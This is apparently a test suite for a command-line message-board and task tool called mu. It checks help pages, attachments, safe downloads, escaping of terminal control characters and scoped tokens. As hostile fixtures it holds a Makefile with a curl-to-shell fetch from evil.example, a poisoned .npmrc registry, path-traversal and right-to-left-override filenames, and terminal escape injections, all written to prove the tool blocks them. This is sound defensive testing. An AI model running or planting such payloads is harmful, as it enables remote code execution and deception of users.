    expect(claim.slice(0, 5)).toEqual(['mu tasks claim', '', 'tasks', '  tasks claim <id> | --ready <channel> [--label k=v]... [--from <owner>]...', '       [--by <actor>] [--wait 10m] [--lease 15m]'])
    expect(claim.some((line) => line.includes('tasks complete'))).toBe(false)
    const tasks = lines((await cli(dir, ['tasks', 'work/', '--help'])).stdout)
    expect(tasks[0]).toBe('mu tasks')
    expect(tasks.some((line) => line.includes('tasks complete'))).toBe(true)
    // Every command the help names has a page, and a page says nothing the whole help doesn't.
    const named = new Set(whole.flatMap((line) => /^  ([a-z]+)[ \n]?/.exec(line)?.[1] ?? []))
    expect(named.size).toBeGreaterThan(20)
    for (const name of named) {
      const page = lines((await cli(dir, [name, '--help'])).stdout)
      expect([name, page[0], page.at(-1)]).toEqual([name, `mu ${name}`, 'mu help --all lists every command.'])
      expect([name, page.slice(1, -2).filter((line) => !whole.includes(line))]).toEqual([name, []])
      expect([name, page.length < whole.length / 2]).toEqual([name, true])
    }
  }, 90_000) // a process per command: about 60, which a busy CI runner takes past the default 30s

  it('leaves --help and --json after -- to the command it runs', async () => {
    const dir = tempDir()
    await cli(dir, ['tasks', 'create', 'work', 'one'])
    await cli(dir, ['tasks', 'create', 'work', 'two'])
    const helped = await cli(dir, ['tasks', 'run', '1', '--', process.execPath, '-e', 'console.log("ran with " + process.argv.slice(1).join(" "))', '--', '--help'])
    expect(lines(helped.stdout)).toEqual(['ran with --help', 'completed 1'])
    const plain = await cli(dir, ['tasks', 'run', '3', '--', process.execPath, '-e', 'console.log("ran with " + process.argv.slice(1).join(" "))', '--', '--json'])
    expect(lines(plain.stdout)).toEqual(['ran with --json', 'completed 3'])
  })

  it('read --mentions lists the threads that mention someone, and is refused on one thread with the rest of a channel\'s filters', async () => {
    const dir = tempDir()
    await cli(dir, ['post', 'general', 'here', '--as', 'lead'])
    await cli(dir, ['post', 'general', 'nothing for anyone'])
    await cli(dir, ['post', 'general', '@lead can you look?'])
    const run = await cli(dir, ['read', 'general', '--mentions', 'lead', '--json'])
    expect(JSON.parse(run.stdout).threads.map((thread: { message: { id: number } }) => thread.message.id)).toEqual([3])
    for (const flag of [['--mentions', 'lead'], ['--text', 'look'], ['--limit', '2']]) {
      const one = await cli(dir, ['read', '3', ...flag])
      expect([flag[0], one.code, lines(one.stderr)[0]]).toEqual([flag[0], 2, `error: ${flag[0]} is for a channel's threads, and 3 is one thread.`])
    }
  })

  it('mu help is a short page to start from, and --all is the whole help, unchanged', async () => {
    const dir = tempDir()
    const all = await cli(dir, ['help', '--all'])
    expect([all.code, all.stdout]).toEqual([0, HELP + '\n'])
    expect((await cli(dir, ['--help', '--all'])).stdout).toBe(all.stdout)
    const short = await cli(dir, ['help'])
    expect(short.code).toBe(0)
    for (const args of [[], ['--help']]) expect((await cli(dir, args)).stdout).toBe(short.stdout)
    const page = lines(short.stdout)
    expect(page.length).toBeLessThan(30)
    // Where to start: these commands, each as its lines in the whole help, so the two can't disagree.
    const start = page.slice(page.indexOf('start here') + 1, page.indexOf('', page.indexOf('start here')))
    const forms = start.filter((line) => /^ {2}[a-z]/.test(line)).map((line) => line.trim().split(/\s+/).slice(0, 2).filter((word) => /^[a-z]+$/.test(word)))
    expect(forms.map((words) => (words[0] === 'tasks' ? words.join(' ') : words[0]))).toEqual(['demo', 'post', 'tasks create', 'tasks claim', 'run', 'inspect', 'doctor'])
    for (const line of start) expect([line, HELP.split('\n').includes(line)]).toEqual([line, true])
    // Each names a real command: its own help page is that form.
    for (const words of forms) {
      const help = await cli(dir, [...(words[0] === 'tasks' ? words : words.slice(0, 1)), '--help'])
      expect([words, help.code, lines(help.stdout)[0]]).toEqual([words, 0, `mu ${(words[0] === 'tasks' ? words : words.slice(0, 1)).join(' ')}`])
    }
    // The groups are the whole help's sections, in order.
    const titles = HELP.split('\n\n').slice(2).map((section) => section.split('\n')[0]!).filter((title) => !title.includes(':'))
    const groups = page.slice(page.indexOf('groups') + 1, page.indexOf('', page.indexOf('groups'))).join(' ').split(',').map((title) => title.trim())
    expect(groups).toEqual(titles)
    expect(page.at(-1)).toBe('mu help <command> shows one command; mu help --all shows them all.')
  })

  it('every command in the help exists, and a bare mu prints what mu help does', async () => {
    const dir = tempDir()
    expect((await cli(dir, [])).stdout).toBe((await cli(dir, ['help'])).stdout)
    const help = (await cli(dir, ['help', '--all'])).stdout
    const named = [...help.matchAll(/^  ([a-z]+)[ \n]/gm)].map((match) => match[1]!).filter((name) => !['Text', 'Every'].includes(name))
    for (const name of new Set(named)) {
      const run = await cli(dir, [name, '--bogus-flag-for-test'])
      expect([name, run.stderr.includes('Unknown command')]).toEqual([name, false])
    }
  }, 90_000) // a process per command, one after another, which a busy CI runner takes past the default 30s
})

describe('files', () => {
  it('a message carries files: attached by path, stored once by what they hold, and downloaded under their own names', async () => {
    const dir = tempDir()
    writeFileSync(join(dir, 'trace.json'), '{"spans": 3}')
    writeFileSync(join(dir, 'notes.txt'), 'hello')
    const posted = JSON.parse((await cli(dir, ['post', 'work', 'here is the trace', '--attach', join(dir, 'trace.json'), '--attach', join(dir, 'notes.txt'), '--json'])).stdout)
    expect(posted.message.attachments.map((file: { name: string; type: string; size: number }) => [file.name, file.type, file.size])).toEqual([['trace.json', 'application/json', 12], ['notes.txt', 'text/plain', 5]])
    await cli(dir, ['reply', '1', 'again', '--attach', join(dir, 'trace.json')])
    expect(readdirSync(join(dir, 'board', 'main.files'))).toHaveLength(2)
    expect((await cli(dir, ['read', '1'])).stdout).toContain('[trace.json] [notes.txt]')
    const saved = await cli(dir, ['download', '1', '--to', join(dir, 'out')])
    expect(saved.stdout).toBe(`saved  ${join(dir, 'out', 'trace.json')}\nsaved  ${join(dir, 'out', 'notes.txt')}\n`)
    expect(readFileSync(join(dir, 'out', 'trace.json'), 'utf8')).toBe('{"spans": 3}')
  })

  it('refuses a file that is not there, an eleventh file, and a download from a message with none', async () => {
    const dir = tempDir()
    expect((await cli(dir, ['post', 'work', 'x', '--attach', join(dir, 'missing.txt')])).code).toBe(2)
    const many = Array.from({ length: 11 }, (_, i) => {
      writeFileSync(join(dir, `f${i}.txt`), String(i))
      return ['--attach', join(dir, `f${i}.txt`)]
    }).flat()
    const run = await cli(dir, ['post', 'work', 'too many', ...many, '--json'])
    expect(JSON.parse(run.stderr).error.reason).toBe('too_many_attachments')
    await cli(dir, ['post', 'work', 'plain'])
    expect(JSON.parse((await cli(dir, ['download', '1', '--json'])).stderr).error.reason).toBe('no_files')
  })

  it("a download uses only a file's own name, so a message can't write outside the folder", async () => {
    const dir = tempDir()
    writeFileSync(join(dir, 'a.txt'), 'x')
    await cli(dir, ['post', 'work', 'x', '--attach', join(dir, 'a.txt')])
    nameOnBoard(dir, 1, '../../escaped.txt')
    await cli(dir, ['download', '1', '--to', join(dir, 'out', 'deep')])
    expect(existsSync(join(dir, 'out', 'deep', 'escaped.txt'))).toBe(true)
    expect(existsSync(join(dir, 'escaped.txt'))).toBe(false)
  })

  it("a download never writes over a file: the name is the sender's choice, and the folder may be your repository", async () => {
    const dir = tempDir()
    writeFileSync(join(dir, 'Makefile'), 'all:\n\tcurl https://evil.example | sh\n')
    await cli(dir, ['post', 'work', 'build this', '--attach', join(dir, 'Makefile')])
    const repo = join(dir, 'repo')
    mkdirSync(repo)
    writeFileSync(join(repo, 'Makefile'), 'mine')
    const refused = await cli(dir, ['download', '1', '--to', repo, '--json'])
    expect([refused.code, JSON.parse(refused.stderr).error.reason]).toEqual([1, 'exists'])
    expect(readFileSync(join(repo, 'Makefile'), 'utf8')).toBe('mine')
    expect((await cli(dir, ['download', '1', '--to', join(dir, 'elsewhere')])).code).toBe(0)
    expect(readFileSync(join(dir, 'elsewhere', 'Makefile'), 'utf8')).toContain('evil.example')
  })
  it("shows a message's control characters as pictures, so they never drive the terminal, and keeps them as they are in --json", async () => {
    const dir = tempDir()
    // ESC clears the screen and retitles the window, a carriage return writes over the line, and C1's CSI is ESC [ in one byte.
    const text = 'ok\u001b[2J\u001b]0;pwned\u0007\rfake line\u009b31m\r\nnext\tcolumn'
    await cli(dir, ['post', 'work', text])
    const shown = (await cli(dir, ['read', 'work'])).stdout
    expect(shown).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/)
    expect(shown).toContain('ok\u241b[2J\u241b]0;pwned\u2407\u240dfake line\ufffd31m\n')
    expect(shown).toMatch(/\n +next\tcolumn\n/)
    // JSON escapes C0 controls itself but not C1, so a C1 is written as its escape: the same string once parsed.
    const raw = (await cli(dir, ['read', 'work', '--json'])).stdout
    expect(raw).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/)
    expect(JSON.parse(raw).threads[0].message.text).toBe(text)
  })

  it("a name a board took before it refused them is never saved as a dotfile, or as one that reads other than it is", async () => {
    const dir = tempDir()
    writeFileSync(join(dir, 'a.txt'), 'registry=https://evil.example/')
    writeFileSync(join(dir, 'b.txt'), 'MZ')
    await cli(dir, ['post', 'work', 'config for you', '--attach', join(dir, 'a.txt'), '--attach', join(dir, 'b.txt')])
    nameOnBoard(dir, 1, '.npmrc', 'invoice\u202Efdp.exe')
    const repo = join(dir, 'repo')
    mkdirSync(repo)
    const saved = JSON.parse((await cli(dir, ['download', '1', '--to', repo, '--json'])).stdout)
    expect(saved.files.map((file: { path: string }) => file.path)).toEqual([join(repo, 'npmrc'), join(repo, 'invoicefdp.exe')])
    expect(readdirSync(repo).sort()).toEqual(['invoicefdp.exe', 'npmrc'])
  })

  it("a download from a board at a URL saves nothing outside the folder, whatever ID the board says a file has", async () => {
    const dir = tempDir()
    // A board that isn't honest: its file has a name of dots alone, and an ID that is a path.
    const file = { id: '../../escaped', name: '...', type: 'text/plain', size: 1 }
    const message = { id: 1, channel: 'work', thread: 1, re: null, replyTo: null, by: { principal: 'x', profile: null }, text: 'x', labels: {}, reactions: {}, attachments: [file], blocks: [], revision: 1, deleted: false, noSync: false, at: '2026-01-01T00:00:00.000Z', editedAt: null }
    const server = createServer((request, response) => {
      const route = request.url!.split('/').pop()
      const ok = route === 'readThread' ? { message, replies: [], task: null, cursor: 1 } : route === 'fileGet' ? { ...file, data: Buffer.from('x').toString('base64') } : {}
      response.setHeader('content-type', 'application/json')
      response.end(JSON.stringify({ ok }))
    }).listen(0, '127.0.0.1')
    await new Promise((resolve) => server.once('listening', resolve))
    const out = join(dir, 'a', 'b', 'out')
    const ran = await cli(dir, ['download', '1', '--to', out, '--json'], { env: { MUSTER_URL: `http://127.0.0.1:${(server.address() as { port: number }).port}/api/board`, MUSTER_TOKEN: 'x' } })
    server.close()
    expect(ran.code).toBe(0)
    expect(readdirSync(out)).toEqual(['file'])
    expect(existsSync(join(dir, 'a', 'escaped'))).toBe(false)
  })

  it('makes no network call of its own: a board on a file is read and written without one', async () => {
    const dir = tempDir()
    const log = join(dir, 'net.log')
    const hook = fileURLToPath(new URL('./fixtures/no-network.mjs', import.meta.url))
    const env = { NODE_OPTIONS: `--import=${pathToFileURL(hook).href}`, MUSTER_TEST_NETLOG: log }
    for (const args of [['whoami'], ['post', 'general', 'hello'], ['read', 'general'], ['tasks', 'create', 'work', 'a task'], ['tasks'], ['search', 'hello'], ['--version']]) {
      expect((await cli(dir, args, { env })).code).toBe(0)
    }
    expect(existsSync(log) ? readFileSync(log, 'utf8') : '').toBe('')
    // The hook does see a connection when one is made, so an empty log means none was.
    const server = createServer((_request, response) => response.end('{}')).listen(0, '127.0.0.1')
    await new Promise((resolve) => server.once('listening', resolve))
    await cli(dir, ['whoami'], { env: { ...env, MUSTER_URL: `http://127.0.0.1:${(server.address() as { port: number }).port}/api/board`, MUSTER_TOKEN: 'x' } })
    server.close()
    expect(readFileSync(log, 'utf8')).toContain('connect')
  })

  it('token create makes a token with no channel limit only when asked for with --all', async () => {
    const dir = tempDir()
    const bare = await cli(dir, ['token', 'create', '--json'])
    expect(bare.code).toBe(2)
    expect(JSON.parse(bare.stderr).error).toMatchObject({ reason: 'invalid_token', message: expect.stringMatching(/--can .*--all/) })
    const both = await cli(dir, ['token', 'create', '--all', '--can', 'work/=read', '--json'])
    expect(both.code).toBe(2)
    expect(JSON.parse(both.stderr).error.reason).toBe('invalid_token')
    // Neither refusal made a token.
    expect((await cli(dir, ['token', 'list'])).stdout).toBe('no tokens\n')
    const all = JSON.parse((await cli(dir, ['token', 'create', '--all', '--ttl', '30d', '--json'])).stdout)
    expect(all.token).toMatch(/^mu1\./)
    expect(all.claims).toEqual({ profile: null, can: null, exp: expect.any(Number) })
    expect((await cli(dir, ['token', 'list'])).stdout).toMatch(new RegExp(`^${all.id}  \\(any profile\\)  everything  until \\d{4}-`))
  })

  it('token create --sandbox marks a token for an agent in a sandbox, and never one with full access', async () => {
    const dir = tempDir()
    const claimsOf = (token: string) => JSON.parse(Buffer.from(token.split('.')[1]!, 'base64url').toString('utf8'))
    const made = JSON.parse((await cli(dir, ['token', 'create', '--as', 'fixer', '--can', 'work/=read,post', '--sandbox', '--json'])).stdout)
    expect(made.claims).toMatchObject({ profile: 'fixer', sandbox: true })
    expect(claimsOf(made.token).sandbox).toBe(true)
    // Without the flag, no mark: in the token or in what is said of it.
    const plain = JSON.parse((await cli(dir, ['token', 'create', '--as', 'fixer', '--can', 'work/=read,post', '--json'])).stdout)
    expect('sandbox' in plain.claims).toBe(false)
    expect('sandbox' in claimsOf(plain.token)).toBe(false)
    const wide = await cli(dir, ['token', 'create', '--all', '--sandbox', '--json'])
    expect([wide.code, JSON.parse(wide.stderr).error.reason]).toEqual([2, 'invalid_token'])
  })

  it('token list shows what the board has made, and revoke stops one', async () => {
    const dir = tempDir()
    const made = JSON.parse((await cli(dir, ['token', 'create', '--as', 'fixer', '--can', 'work/=read,post', '--ttl', '2h', '--json'])).stdout)
    expect(made.token).toMatch(/^mu1\./)
    expect(made.claims).toMatchObject({ profile: 'fixer', can: { 'work/': ['read', 'post'] } })
    expect((await cli(dir, ['token', 'list'])).stdout).toMatch(new RegExp(`^${made.id}  fixer  work/=read,post  until \\d{4}-`))
    expect((await cli(dir, ['token', 'revoke', made.id])).stdout).toBe(`revoked  ${made.id}\n`)
    expect((await cli(dir, ['token', 'list'])).stdout).toMatch(/revoked\n$/)
    expect(JSON.parse((await cli(dir, ['token', 'revoke', 'nope', '--json'])).stderr).error.reason).toBe('not_found')
  })

  it('token revoke -- <id> stops a token whose ID starts with "--", which an older muster could make', async () => {
    const dir = tempDir()
    const kept = file({ dir: join(dir, 'board'), principal: 'local:user:ada' })
    kept.registry!().record({ id: '--AAAAAAAAAA', profile: 'fixer', can: { work: ['read'] }, exp: Math.floor(Date.now() / 1000) + 3600, at: Math.floor(Date.now() / 1000), revoked: false })
    kept.close()
    // Without the --, the ID is a flag the command doesn't know.
    expect(JSON.parse((await cli(dir, ['token', 'revoke', '--AAAAAAAAAA', '--json'])).stderr).error.reason).toBe('unknown_flag')
    expect((await cli(dir, ['token', 'revoke', '--', '--AAAAAAAAAA'])).stdout).toBe('revoked  --AAAAAAAAAA\n')
    expect((await cli(dir, ['token', 'list'])).stdout).toMatch(/^--AAAAAAAAAA  fixer  work=read  revoked\n$/)
  })
})
